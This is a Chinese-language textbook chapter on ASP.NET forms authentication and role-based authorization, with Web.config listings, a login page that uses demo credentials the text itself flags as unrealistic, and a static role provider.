# 身份验证与授权

在本章中，我们将探讨 `ASP.NET` 对*身份验证*和*授权*的支持。身份验证是识别用户的过程。授权是控制用户对应用程序不同部分访问权限的过程。我们将非常聚焦于技术和特性。为此，我们使用在示例项目的类中静态定义的非常简单的数据。这虽然不太现实，但我们保证你将完全理解这些重要过程在 `ASP.NET` 应用程序中是如何执行的。在第 26 章中，我们将基于本章内容，向你展示如何处理真实的用户数据。

### 准备示例项目

在本章中，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 模板创建了一个名为 `ManagingUsers` 的项目。为了准备本章的示例，我们需要在项目中创建三个新文件夹，名称如下：

*   `App_Start`
*   `Account`
*   `Admin`

我们将在本章后面向项目添加一些 URL 路由，并在 `App_Start` 文件夹中创建了一个名为 `RouteConfig.cs` 的新类文件。你可以在清单 25-1 中查看此文件的内容。

**清单 25-1**. `/App_Start/RouteConfig.cs` 文件的内容

```
using System.Web.Routing;

namespace ManagingUsers {
    public class RouteConfig {
        public static void RegisterRoutes(RouteCollection routes) {
        }
    }
}
```

我们将在本章后面定义所需的具体路由。作为准备，我们添加了一个全局应用程序类，该类调用了我们在上一个清单中定义的 `RegisterRoutes` 方法。你可以在清单 25-2 中查看 `Global.asax.cs` 文件的内容。

**清单 25-2**. `Global.asax.cs` 文件的内容

```
using System;
using System.Web.Routing;

namespace ManagingUsers {
    public class Global : System.Web.
```


```csharp
HttpApplication {
    protected void Application_Start(object sender, EventArgs e) {
        RouteConfig.RegisterRoutes(RouteTable.Routes);
    }
}
```

这与我们在第 23 章中设置 URL 路由的方法相同。我们添加了两个简单的 Web Forms，用于显示文件名，以便我们能够区分当前显示的是哪个表单。我们将第一个 Web Form 命名为 `Default.aspx`，你可以在清单 25-3 中看到其内容。

**清单 25-3.** `Default.aspx` 文件的内容

```aspx-csharp
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="ManagingUsers.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
</head>
<body>
    <p>This is Default.aspx</p>
</body>
</html>
```

在解决方案资源管理器中右键单击 `Default.aspx` Web Form，然后从弹出菜单中选择 `Set As Start Page`。我们在 `Admin` 文件夹中创建了第二个 Web Form，并将其命名为 `Restricted.aspx`。你可以在清单 25-4 中看到此文件的内容。

**清单 25-4.** `/Admin/Restricted.aspx` 文件的内容

```aspx-csharp
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Restricted.aspx.cs" Inherits="ManagingUsers.Admin.Restricted" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
</head>
<body>
    <p>This is /Admin/Restricted.aspx</p>
</body>
</html>
```

我们尚未修改这两个 Web Form 的代码隐藏类——它们只是用于演示授权的占位符。

### 理解表单身份验证

我们将首先研究 `ASP.NET` 框架处理身份验证的方式，身份验证是识别用户并将用户身份与其发出的请求关联起来的过程。`ASP.NET` 支持两种身份验证。第一种是*表单身份验证*，即用户的身份作为 HTTP 请求的一部分（通常以 cookie 形式）进行传输。第二种身份验证是 *Windows 身份验证*，即用户的身份通过参与 Active Directory 服务来获取。

![image](img/sq.jpg) **注意** 我们完全不打算使用 Windows 身份验证。它仅限于内部网络使用，即使在企业环境中也不那么广泛使用。你可以在 `http://msdn.microsoft.com/en-us/library/907hb5w9(v=vs.100).aspx` 找到关于 Windows 身份验证工作原理的详细信息。

我们将使用表单身份验证，这是最常用的方式，并且能够跨互联网工作，还能与外部身份验证服务（例如 Google、Microsoft、Facebook 等提供的服务）集成。（我们不会演示此功能，但你可以在 `http://blogs.msdn.com/b/webdev/archive/2012/08/15/oauth-openid-support-for-webforms-mvc-and-webpages.aspx` 获取详细信息。）

在接下来的章节中，我们将向你展示如何配置和使用 `ASP.NET` 表单身份验证。然后，我们将向你展示如何应用成员资格功能来存储和管理用户数据。身份验证始于我们向用户索要凭据，对于 Web 应用程序来说，这通常表现为用户名和密码。我们验证这些凭据，如果一切正常，我们会在响应中添加一个 cookie，并向浏览器发送重定向指令。

![image](img/sq.jpg) **提示** 身份验证的前奏通常是对某个 URL 的请求，该 URL 仅对特定用户可用，而 `ASP.NET` 在用户身份被识别之前无法确定是否应授予访问权限。这导致了身份验证质询。我们将在本章后面解释如何限制对 URL 的访问。

我们必须重定向请求，因为表单身份验证系统由一个名为 `FormsAuthentication` 的模块驱动，该模块处理 `AuthenticateRequest` 生命周期事件（参见第 13 章）。如果请求包含身份验证 cookie，该模块会使用它来将用户身份与请求关联起来，从而避免用户在每次发出请求时都被索要凭据。来自用户的请求会自动与用户身份关联，直到 cookie 过期，此时我们需要再次向用户索要凭据，重新开始该过程。

### 理解多因素身份验证

大多数 Web 应用程序要求用户通过提供唯一标识符（用户名）和只有他们自己知道的密码来证明自己的身份。这被称为单因素身份验证。依赖单一密码的好处在于简单——实现简单，使用也简单。缺点在于它过分强调了密码的质量。密码*越强*，其他人就越难猜中。但让密码变强又要求用户记住越来越复杂且毫无意义的字符序列。

我们最近开始使用一个 Web 应用程序，该应用程序为用户分配密码，并且每 30 天自动更改一次。我们最初的密码是 `oIyCS*4U²lw`，并且我们收到了严格的指示，要求不要将其写下来。这个系统的创建者只是在自欺欺人——首先，任何用户都不可能记住那个密码；更重要的是，这样的密码并不能提高安全性。强密码很难记住，但考虑到近期低成本并行计算方面的进步，在几天甚至几小时内破解它们却轻而易举。

一些 Web 应用程序已经开始采用多因素身份验证，即用户除了提供密码之外，还需要提供其他信息。Microsoft 已经开始通过电子邮件发送唯一的访问代码，必须输入该代码才能验证重要的服务帐户。Google 有一个涉及短信的类似系统。其他公司正在使用来自 RSA 等公司的物理令牌。这些方法在企业应用程序中已经流行了几年。它们要求用户将 PIN 码输入到一个小型设备中，该设备会生成一个唯一的、有时效性的访问代码。

多因素身份验证降低了恶意用户冒充你用户的可能性，但这是以牺牲便利性为代价的。如果你的应用程序需要唯一代码，用户必须始终能够访问该代码的来源，无论是手机、SecureID 令牌还是电子邮件帐户。它还要求你提供一个管理系统来处理代码生成过程，包括更换用于生成代码的设备。

为应用程序选择合适的身份验证类型需要仔细思考。你需要在用户的便利性与帐户或应用程序被攻破的影响之间取得平衡。你应该密切关注你的用户对你的服务的重视程度以及竞争有多激烈。例如，如果你在一个跟踪购物清单的应用程序上要求双因素身份验证并实施严格的密码策略，你会发现你的用户会非常少。另一方面，如果你创建一个只需要一个简单密码的银行应用程序，你可以预期会受到恶意用户的大量关注。

与所有与安全相关的问题一样，找到正确的平衡点很难。你必须仔细考虑你的目标，进行周密的规划，并寻求专家对你的计划及其实现进行验证。你还必须接受这样一个事实：不存在完全安全的应用程序，并且要理解帐户会被攻破——最重要的是，你必须能够在发生这种情况时发现它，并制定可靠的应对措施。

### 配置 `ASP.NET`


### NET 身份验证

我们的首要任务是配置身份验证，这需要在 `Web.config` 文件中完成。在清单 25-5 中，你可以看到我们是如何创建初始配置的。

**清单 25-5**. 在 `Web.config` 文件中配置身份验证

```xml
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
    <authentication mode="Forms">
      <forms timeout="120">
      </forms>
    </authentication>
  </system.web>
</configuration>
```

`authentication` 元素应用于 `Web.config` 文件的 `system.web` 部分，用于通过 `mode` 属性告知 `ASP.NET` 框架我们想要使用哪种身份验证方式。我们将该属性设置为 `Forms`，表示我们希望启用表单身份验证（另一个支持的值是 `Windows`，它启用 Active Directory 选项）。我们通过 `forms` 元素来配置表单身份验证，该元素定义在 `authentication` 内部。`forms` 元素定义了表 25-1 中所示的属性。虽然配置选项很多，但默认值适用于大多数项目。

表 25-1. `authentication`/`forms` 元素定义的属性

| 名称 | 描述 |
| --- | --- |
| `cookieless` | 定义是使用 Cookie 来标识用户，还是将用户信息编码到 URL 中。其值包括 `UseCookies`（始终使用 Cookie）、`UseUri`（从不使用 Cookie）、`AutoDetect`（如果设备支持则使用 Cookie）和 `UseDeviceProfile`（如果浏览器支持则使用 Cookie）。默认值为 `UseDeviceProfile`。 |
| `defaultUrl` | 指定身份验证后浏览器将重定向到的 URL。（我们将在本章后面解释其工作原理。） |
| `Domain` | 指定身份验证 Cookie 的域。默认值为空字符串 (`""`)。设置此属性允许你在子域之间共享 Cookie——例如，如果你的应用程序托管在 `www.example.com`，将域设置为 `example.com` 将导致浏览器将 Cookie 添加到对 `example.com` 域中所有主机的请求中。 |
| `enableCrossAppRedirects` | 当设置为 `True` 时，经过身份验证的用户可以被重定向到其他配置合适的应用程序。详细信息请访问 `http://msdn.microsoft.com/en-us/library/eb0zx8fc(v=vs.100).aspx`。 |
| `loginUrl` | 指定当请求针对需要身份验证的 URL 且请求中不包含身份验证令牌时，浏览器将重定向到的 URL。（我们将在本章后面解释其工作原理。） |
| `Name` | 设置用于将用户身份与浏览器发出的请求关联起来的 Cookie 名称。 |
| `Path` | 指定 Cookie 的路径。默认值为 `/`，表示该 Cookie 适用于整个站点。请谨慎更改——浏览器对 Cookie 路径很敏感，如果 Cookie 中指定的路径与请求的 URL 不匹配，浏览器将忽略身份验证 Cookie。 |
| `Protection` | 指定如何保护身份验证 Cookie。其值包括 `Encryption`（Cookie 被加密）、`Validation`（Cookie 内容被验证以确保未被修改）、`All`（Cookie 被加密*并*验证）和 `None`（Cookie 完全不受保护）。（应谨慎使用 `None` 值，因为它会使冒充其他用户变得极其简单。）默认值为 `All`。 |
| `requireSSL` | 当设置为 `True` 时，此属性配置身份验证 Cookie，使得浏览器仅会为通过 SSL 发出的请求提交该 Cookie。默认值为 `False`。我们建议你启用此属性，因为它有助于防止身份验证 Cookie 被捕获并添加到恶意请求中以冒充用户。 |
| `slidingExpiration` | 当设置为 `True` 时，每次收到请求都会更新身份验证 Cookie，以便 `timeout` 属性的值相对于用户最近发出的请求来应用。当设置为 `false` 时，`timeout` 属性的值相对于身份验证的时刻来应用。默认值为 `True`。 |
| `ticketCompatibilityMode` | 指定身份验证过期日期的表示方式。`Framework20` 值使用本地时间，`Framework40` 值使用 UTC。默认值为 `Framework20`，但如果你的应用程序使用单个 URL 部署，但由位于不同时区的数据中心支持，则应使用 `Framework40`。 |
| `Timeout` | 指定 Cookie 过期前的分钟数。如果 `slidingExpiration` 属性设置为 `True`，则 Cookie 会更新，将过期时间设置为相对于最近一次请求。否则，过期时间设置为相对于身份验证的时刻。默认值为 `30`，代表 30 分钟。 |

从清单中可以看出，除了 `time` 属性外，我们接受了所有默认值，我们将该属性设置为使身份验证 Cookie 在两小时后过期。

### 执行身份验证

我们在 `Account` 文件夹中添加了一个名为 `Login.aspx` 的 Web 窗体，以演示对用户进行身份验证的过程。你可以在清单 25-6 中看到此文件的内容。

**清单 25-6**. `/Account/Login.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Login.aspx.cs" Inherits="ManagingUsers.Account.Login" %>
<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
    <title></title>
    <style>
        div.details { margin-bottom: 20px; }
        div { margin-top: 5px; }
        label { width: 90px; display: inline-block; }
        button {margin: 10px 10px 0 0;}
    </style>
</head>
<body>
    <div class="details">请求已通过身份验证：<%: GetRequestStatus() %></div>
    <div class="details">当前用户是：<%: GetUser() %></div>
    <form id="form1" runat="server">
        <div><label>用户：</label><input name="user"/></div>
        <div><label>密码：</label><input type="password" name="pass"/></div>
        <div>
            <button name="action" value="login" type="submit">登录</button>
            <button name="action" value="logout" type="submit">注销</button>
        </div>
    </form>
</body>
</html>
```

![image](img/sq.jpg) **注意** 惯例是将执行身份验证的 Web 窗体放入名为 `Account` 的文件夹中。你不必遵循此命名约定，但建议坚持使用专用文件夹的想法。当我们转向讨论授权时，会解释为什么这样做很有用。

此 Web 窗体包含一个 `form` 元素，其中包含用于捕获用户名和密码的 `input` 元素，以及用于登录和注销应用程序的按钮。你可以在清单 25-7 中看到 `/Account/Login.aspx.cs` 代码隐藏文件，我们用它来处理身份验证请求。我们还定义了 Web 窗体中的代码块调用的方法，以显示身份验证信息。（我们将在本章后面解释涉及的属性和类。）

**清单 25-7**. `/Account/Login.aspx.cs` 文件的内容

```csharp
using System;
using System.Web.Security;

namespace ManagingUsers.Account
{
    public partial class Login : System.Web.UI.
```



### 页面

```csharp
protected void Page_Load(object sender, EventArgs e) {
    if (IsPostBack) {
        string user = Request["user"];
        string pass = Request["pass"];
        string action = Request["action"];
        if (action == "login" && user == "Joe" && pass == "secret") {
            FormsAuthentication.SetAuthCookie(user, false);
        } else {
            FormsAuthentication.SignOut();
        }
        Response.Redirect(Request.Path);
    }
}

protected string GetUser() {
    return Context.User.Identity.Name;
}

protected bool GetRequestStatus() {
    return Request.IsAuthenticated;
}
```

您可以在图 25-1 中看到该 Web 窗体在浏览器中的显示效果。

![9781430242543_Fig25-01.jpg](img/9781430242543_Fig25-01.jpg)

图 25-1. `AuthTest.aspx` Web 窗体的输出

![image](img/sq.jpg) **提示** 请注意，我们以明文形式显示了密码。在转向更实际的示例时，我们不会这样做，但这有助于让最初的演示更容易理解。此外，即使当用户未登录时，我们也显示了一个注销按钮。在实际项目中我们也不会这样做，但本章后面将使用另一个按钮来演示一个特定功能。

### 验证用户身份

关于表单身份验证，最重要的一点是理解：**我们**负责验证用户的凭据。简而言之，表单身份验证系统会处理身份验证 Cookie，并确保在身份验证完成后，一个身份与请求相关联，但这些都不会自动发生。这种方法的好处是，我们可以处理任何需要的凭据类型，并以任何我们选择的方式验证这些凭据。（有关不同凭据类型的详细信息，请参阅侧边栏“了解多重身份验证”。）

![image](img/sq.jpg) **注意** `ASP.NET` 附带了一些可用于执行身份验证的控件。它们是对本章所述功能的封装。我们将在第 3 部分中向您展示它们的工作原理。

当用户在 `Account/Login.aspx` Web 窗体中单击 `Log In` 按钮时，浏览器会将凭据提交给服务器。我们通过将数据与静态定义的字符串进行比对来验证它们，如下所示：

```csharp
...
if (action == "login" && user == "Joe" && pass == "secret") {
    FormsAuthentication.SetAuthCookie(user, false);
...
```

这不是构建应用程序的可持续方式——只有一个用户，并且只能通过修改应用程序代码来更改其密码——但它为我们提供了一个很好的简单起点，类似于我们在第 7 章中为 `SportsStore` 应用程序所使用的起点。我们将在第 26 章中向您展示如何正确存储用户凭据。

我们从用户名和密码的 `input` 元素中检索值，并检查它们是否与我们的静态定义值匹配。如果用户名是 `Joe` 且密码是 `secret`，我们就进入此示例的关键步骤，即告诉表单身份验证系统将一个身份验证 Cookie 添加到发送回客户端的响应中。我们通过调用静态方法 `FormsAuthentication.SetAuthCookie` 来实现这一点。`FormsAuthentication` 类是进入表单身份验证系统的入口，并定义了表 25-2 中所示的属性和方法。

表 25-2. `FormsAuthentication` 类定义的方法和属性

| 名称 | 描述 |
| --- | --- |
| `IsEnabled` | 如果应用程序配置为使用表单身份验证，则返回 `true`。 |
| `GetAuthCookie(user, persist)` | 为指定用户创建身份验证 Cookie。第二个参数是一个 `bool` 值，当为 `true` 时，会创建一个可以跨越当前会话的 Cookie。更常见的是使用 `SetAuthCookie` 方法，该方法会创建 Cookie 并将其一步添加到响应中。 |
| `GetRedirectUrl(user, persist)` | 返回查询字符串中指定的重定向 URL，用户完成身份验证后应返回到该 URL。我们将在“了解授权与身份验证集成”部分演示重定向 URL 的使用。 |
| `RedirectFromLoginPage(user, persist)` | 设置身份验证 Cookie，并将浏览器重定向到用于请求身份验证的查询字符串中指定的返回 URL。我们将在“了解授权与身份验证集成”部分解释此 URL 的用法。 |
| `RedirectToLoginPage()` | 将浏览器重定向到由 `loginUrl` 配置属性指定的 URL。我们将在“综合运用”部分演示此 URL 的用法。 |
| `SetAuthCookie(user, persist)` | 为指定用户创建身份验证 Cookie 并将其添加到结果中。第二个参数指定该 Cookie 是否可以跨会话持久化。 |
| `SignOut()` | 从响应中移除身份验证 Cookie，这意味着浏览器后续的请求将不会被验证。（严格来说，此方法并非移除 Cookie——它会创建一个过期日期为 1999 年的新身份验证 Cookie，这会导致浏览器在后续请求中不包含该 Cookie。） |

![image](img/sq.jpg) **注意** 除了表中所示的方法和属性外，`FormsAuthentication` 类还定义了与表 25-1 中描述的 `Web.config` 文件中 `forms` 元素所定义属性相对应的属性，这些属性允许您检查（但不能更改）配置值。例如，`FormsAuthentication.Timeout` 属性返回 `timeout` 属性的值。为简洁起见，我们未在表中列出这些属性，并且因为在项目中很少需要用到它们。

从表 25-2 中，您可以看到我们的代码隐藏方法使用了 `SetAuthCookie` 来创建身份验证 Cookie 并将其添加到响应中。类似地，如果用户单击 `Log Out` 按钮，我们会调用 `SignOut` 方法来取消对用户的授权。

您可以通过启动应用程序、请求 `/Account/Login.aspx` Web 窗体、输入用户名和密码并单击 `Log In` 来测试我们的身份验证代码。如果您输入用户名 `Joe` 和密码 `secret`，则会生成一个新的身份验证 Cookie。如果您输入不同的用户名或密码，或者单击 `Log Out` 按钮，则会调用 `SignOut` 方法并移除身份验证 Cookie。

添加或移除身份验证 Cookie 不会改变当前请求的身份验证状态。该更改会应用于 `HttpResponse` 对象，并在当前请求结束时发送回浏览器。要看到变化，我们需要浏览器发出后续请求。这就是为什么我们在调用 `SetAuthCookie` 或 `SignOut` 方法后，会调用 `Response.Redirect` 方法来重定向浏览器。为简单起见，我们将浏览器重定向到当前的 Web 窗体，以便立即看到变化，但在本章后面开始结合使用授权和身份验证时，我们将更有意义地使用重定向。

![image](img/sq.jpg) **注意** Cookie 的内容使用称为计算机密钥的密钥进行加密。默认情况下，此密钥是自动生成的，并且每台服务器都有自己的密钥。如果您正在创建一个需要处理彼此身份验证 Cookie 的服务器场，则需要显式设置一个计算机密钥。



这是通过 `machineKey` 配置元素完成的，该元素在 `http://msdn.microsoft.com/en-us/library/w8h3skw9(v=vs.100).aspx` 中有详细说明。

### 获取身份验证信息

我们可以通过 `HttpRequest` 和 `HttpContext` 对象获取有关请求身份验证方式的信息。当当前请求已通过身份验证时，`HttpRequest.IsAuthenticated` 属性返回 `true`，否则返回 `false`（这本质上告诉您请求是否包含有效的身份验证 Cookie）。

`HttpContext.User` 对象返回一个实现了 `IPrinciple` 接口的对象，该接口定义在 `System.Security.Principal` 命名空间中。`IPrinciple` 接口定义了表 25-3 中所示的成员。

表 25-3。IPrinciple 接口定义的成员

| 名称 | 描述 |
| --- | --- |
| `Identity` | 返回已通过身份验证的用户标识，该标识由一个实现了 `IIdentity` 接口的对象表示。 |
| `IsInRole(string)` | 检查用户是否已被分配指定的角色。这是我们在下一节中解释的授权功能的一部分。 |

![image](img/sq.jpg) **提示** `HttpApplication.User` 属性也会返回一个 `IPrincipal` 对象，但如果没有与该请求关联的对象，则会抛出异常。我们在第 13 章中提到，某些 `HttpContext` 属性会抛出异常，并解释了我们使用 `HttpContext` 的对应属性，这些属性会返回 `null` 而不是抛出异常。

在本章的这一部分，我们关注的是 `Identity` 属性，它返回一个实现了 `System.Security.Principal.IIdentity` 接口的对象。该接口定义了表 25-4 中所示的属性。

表 25-4。IIdentity 接口定义的属性

| 名称 | 描述 |
| --- | --- |
| `AuthenticationType` | 返回一个描述用户身份验证机制的字符串，对于表单身份验证，该值为 `Forms`。 |
| `IsAuthenticated` | 如果用户已通过身份验证，则返回 `true`。（如果您从 `HttpContext` 对象以外的来源接收到 `IIdentity` 实现对象，这会很有用，但在大多数应用程序中不会发生这种情况。） |
| `Name` | 返回当前用户的名称，如果请求未通过身份验证，则返回空字符串（`""`）。 |

在 `IIdentity` 接口定义的属性中，`Name` 是最有用的，因为它允许我们通过应用第 18 章中描述的技术来加载用户的配置文件数据。使用这些表格，您可以理解 `/Account/Login.aspx.cs` 文件中的代码隐藏方法提供给 Web Form 中代码块的信息。我们显示已通过身份验证的用户名称以及请求是否已通过身份验证。您可以在图 25-2 中看到以 `Joe` 身份进行身份验证然后注销的效果。

![9781430242543_Fig25-02.jpg](img/9781430242543_Fig25-02.jpg)

图 25-2。使用 /Account/Login.aspx Web Form 进行身份验证和注销

### 执行授权

一旦我们通过身份验证识别了用户，就可以应用*授权*来授予用户对应用程序特定部分的访问权限。在接下来的章节中，我们将配置角色系统并创建一个简单的角色信息提供程序。我们将重点介绍 `ASP.NET` 提供的授权机制。我们将在第 26 章中回到角色数据如何存储和管理的问题。

#### 理解授权与身份验证的集成

授权依赖于身份验证。

在知道用户是谁之前，我们无法确定用户有权访问应用程序的哪些部分。`ASP.NET` 将身份验证巧妙地集成到授权过程中，这样当需要授权的请求到达但没有身份验证 Cookie 时，浏览器会自动重定向到一个 Web Form，以便用户可以进行身份验证。

重定向的使用很好地契合了使用 Cookie 管理身份验证的方式，允许添加或过期 Cookie。为了演示此模型的工作原理，我们在 `Web.config` 文件中添加了一个简单的授权策略，并对授权配置进行了简单更改，如清单 25-8 所示。

**清单 25-8**。在 Web.config 文件中创建简单的授权策略

```
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <authentication mode="Forms">
        <forms timeout="120" loginUrl="/Account/Login.aspx" defaultUrl="/Default.aspx">
        </forms>
      </authentication>

      <authorization>
        <deny users="?"/>
      </authorization>

    </system.web>
</configuration>
```

我们使用 `authorization` 元素来定义策略。我们将在后面的章节中详细讨论这个元素，但我们添加的 `deny` 元素使用通配符来阻止未经身份验证的用户访问应用程序中的任何 Web Form。实际上，我们告诉 `ASP.NET` 拒绝任何不包含身份验证 Cookie 的请求，并要求用户执行身份验证。

请注意，我们为 `forms` 元素添加了 `loginUrl` 属性。当请求需要授权但尚未通过身份验证时，将使用此属性的值来重定向浏览器。根据我们的配置，浏览器将被重定向到 `Account/Login.aspx` Web Form。您可以通过启动应用程序并请求 `Default.aspx` Web Form 来了解其工作原理。该请求将被授权系统拦截，并通过重定向到如下 URL 来转交给身份验证处理：

```
http://localhost:17072/Account/Login.aspx?ReturnUrl=%2fDefault.aspx
```

请注意，查询字符串包含一个 `ReturnUrl` 值，该值指定了用户请求的 Web Form。表单身份验证使我们能够实现自己的身份验证 Web Form，并且它使我们能够相当容易地做到这一点。

我们现在可以更新 `Account/Login.aspx` Web Form，使其适应身份验证/授权模型。在清单 25-9 中，您可以看到我们如何更新了 `Login.aspx.cs` 代码隐藏文件中的 `Page_Load` 方法。

**清单 25-9**。更新 /Account/Login.aspx.cs 文件中的 Page_Load 方法

```
...
protected void Page_Load(object sender, EventArgs e) {
    if (IsPostBack) {
        string user = Request["user"];
        string pass = Request["pass"];
        string action = Request["action"];
        if (action == "login" && user == "Joe" && pass == "secret") {
            FormsAuthentication.RedirectFromLoginPage(user, false);
        } else {
            FormsAuthentication.SignOut();
            Response.Redirect(Request.Path);
        }
    }
}
...
```

我们调用静态方法 `FormsAuthentication.RedirectFromLoginPage` 来重定向用户最初请求的 URL。此方法的作用是在一步中设置身份验证 Cookie 并将浏览器重定向回查询字符串中指定的 URL。

#### 测试身份验证重定向

要查看我们创建的效果，请启动应用程序并请求 `/Default.aspx` URL。您的浏览器将被重定向到 `/Account/Login.aspx` Web Form。



如果你使用用户名 `Joe` 和密码 `secret` 进行身份验证，你将被重定向回 `/Default.aspx` URL。其他凭据将把你返回到 `Login.aspx` Web 表单，以便你可以重试。我们将在本章后面的“整合所有内容”部分中让这个过程更加友好。

![image](img/sq.jpg) **提示** 如果查询字符串中没有 URL，`RedirectFromLoginPage` 将使用我们添加到 `Web.config` 文件中 `forms` 元素的 `defaultUrl` 属性的值。当用户直接导航到身份验证 Web 表单时，这非常有用。

### 创建授权策略

现在你已经了解了身份验证和授权功能如何协同工作，我们可以继续创建更复杂和全面的授权策略了。

我们可以通过四种不同的方式授权对 Web 表单的访问。第一种方法是授予所有请求访问权限，包括那些未经身份验证的请求。这对于你不介意公开提供且无需跟踪用户使用情况的内容非常有用。示例包括帮助页面、宣传材料和密码恢复工具。

第二种方法是限制仅允许经过身份验证的用户访问。我们不关心用户是谁，只要他或她提供了有效的凭据即可。这就是我们在上一节中所做的，对于应该始终对所有用户可用但对公众没有价值的内容（例如客户服务、账户管理和支付管理）来说，这是一种有用的技术。

第三种方法是限制仅允许特定用户访问。我们建议你避免使用此选项，除非是用于最简单和最小的应用程序，因为用户的详细信息包含在授权策略中，而授权策略又包含在 `Web.config` 文件中。这意味着添加新用户或更改用户的授权需要部署应用程序的更新，并且，如果你对软件质量持认真态度，这将需要一轮测试以确保更改不会引入任何问题。

相反，我们建议你使用最后一种方法，即使用*角色*。每个角色在应用程序内都有一个唯一的名称。当一个角色与一个用户关联时，我们就说该用户*处于该角色中*。一个用户可以在零个、一个或多个角色中，一个角色可以与零个、一个或多个用户关联。用户和角色之间的映射由*角色提供程序*管理，这是一个 `ASP.NET` 查询以确定用户是否处于特定角色中的类。大多数角色提供程序将用户和角色之间的映射存储在 SQL 数据库中。（该提供程序还负责管理角色及其中的用户的操作——我们将在第 26 章中回到这一点。）

使用角色（而不是单个用户名）来管理访问意味着我们最终会得到一个更简洁的授权策略，并且当用户的访问权限发生变化时，我们不必更新该策略。相反，我们告诉角色提供程序，用户与我们角色之间的映射已经改变。

### 创建简单的角色提供程序

在创建授权策略之前，我们需要创建一个简单的角色提供程序。大多数角色提供程序将角色详细信息存储在 SQL 数据库中，我们将在第 26 章中向你展示执行此操作的 Microsoft 提供程序。在本章中，我们希望专注于技术而不是提供程序的实现，因此我们将使用硬编码的数据值创建一个角色提供程序，就像我们在上一节中对身份验证所做的那样。在清单 25-10 中，你可以看到我们添加到项目中并用于定义角色提供程序的 `StaticRoleProvider.cs` 文件的内容。

***清单 25-10***。`StaticRoleProvider.cs` 文件的内容

```
using System.Web.Security;

namespace ManagingUsers {
    public class StaticRoleProvider : RoleProvider {

        public override void AddUsersToRoles(string[] usernames, string[] roleNames) {
            // 不执行任何操作
        }

        public override string ApplicationName { get; set;}

        public override string[] FindUsersInRole(string roleName,
                string usernameToMatch) {
            return roleName == "users" && usernameToMatch == "Joe" ?
                new string[] { "Joe" } : new string[0];
        }

        public override string[] GetAllRoles() {
            return new string[] { "users", "admins" };
        }

        public override string[] GetRolesForUser(string username) {
            return username == "Joe" ? new string[] {"users"} : new string[0];
        }

        public override string[] GetUsersInRole(string roleName) {
            return roleName == "users" ? new string[] { "Joe" } : new string[0];
        }

        public override bool IsUserInRole(string username, string roleName) {
            return username == "Joe" && roleName == "users";
        }

        public override void RemoveUsersFromRoles(string[] usernames,
            string[] roleNames) {
            // 不执行任何操作
        }

        public override bool RoleExists(string roleName) {
            return roleName == "users" || roleName == "admins";
        }

        public override void CreateRole(string roleName) {
            // 不执行任何操作
        }

        public override bool DeleteRole(string roleName, bool throwOnPopulatedRole) {
            return true;
        }
    }
}
```

![image](img/sq.jpg) **提示** 你可以在第 26 章中了解如何访问角色提供程序的功能，我们将在其中展示 `System.Web.Security.Roles` 类的使用。

我们的提供程序定义了两个角色——`users` 和 `admins`。用户 `Joe` 处于 `users` 角色中，但不在 `admins` 角色中。角色提供程序派生自抽象类 `System.Web.Security.RoleProvider`，该类定义了将用户映射到角色以及将角色映射到用户的方法，以及管理角色及其包含的用户的方法。我们不打算详细讨论 `RoleProvider` 类，因为方法名称和参数不言自明，并且我们强烈建议你不要编写任何与安全相关的自定义代码。在第 26 章中，我们将用 Microsoft 的标准且经过充分测试的提供程序替换我们的自定义提供程序。

我们使用 `Web.config` 文件来告诉 `ASP.NET` 我们希望如何为应用程序提供角色信息，如清单 25-11 所示。

***清单 25-11***。在 `Web.config` 文件中配置角色

```
<?xml version="1.0"?>
<configuration>

    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <authentication mode="Forms">
        <forms timeout="120" loginUrl="/Account/Login.aspx" defaultUrl="/Default.aspx">
        </forms>
      </authentication>

      <roleManager enabled="true" cacheRolesInCookie="false" defaultProvider="Static">
        <providers>
          <add name="Static" type="ManagingUsers.StaticRoleProvider"/>
        </providers>
      </roleManager>

      <authorization>
        <deny users="?"/>
      </authorization>

    </system.web>

</configuration>
```

![image](img/sq.jpg) **提示** 请注意，角色提供程序配置元素并未指定角色本身。关于用户所在角色的信息被委托给了角色提供程序。在本章中，我们的角色在 `StaticRoleProvider` 类中是硬编码的，但在实际项目中，你需要使用角色提供程序来创建你将在授权策略中依赖的角色。我们将在第 26 章中演示如何执行此操作。



我们使用`roleManager`属性配置角色功能，该属性定义在`Web.config`文件的`system.web`节中。`roleManager`元素定义了我们在表 25-5 中描述的属性。

表 25-5. `roleManager`配置属性定义的属性

| 名称 | 描述 |
| --- | --- |
| `cacheRolesInCookie` | 当为`true`时，此属性指定将用户分配的角色存储在 cookie 中，用作缓存以避免调用角色提供程序。默认值为`false`。 |
| `cookieName` `cookiePath` `cookieProtection` `cookieRequireSSL` `cookieSlidingExpiration` `cookieTimeout` `cookiePersistentCookie` `domain` | 这些属性控制用于缓存角色信息的 cookie，并对应于`forms`元素定义的具有类似名称的属性，如表 25-1 所述。 |
| `defaultProvider` | 指定默认用于执行授权的角色提供程序类的名称。 |
| `enabled` | 指定是否启用角色管理。默认值为`false`。 |
| `maxCachedResults` | 指定角色 cookie 中缓存的最大角色名称数。默认值为 25。 |

使用表 25-5，您可以看到我们的配置启用了角色管理，禁用了使用 cookie 缓存角色，并将名为`Static`的提供程序设置为默认提供程序。

`roleManager/providers`属性定义了一个角色提供程序类集合，该集合使用`add`、`remove`和`clear`元素进行管理。我们使用了一个`add`元素，以名称`Static`注册了`StaticRoleProvider`类，该名称与我们为`roleManager.defaultProvider`属性指定的值相对应。

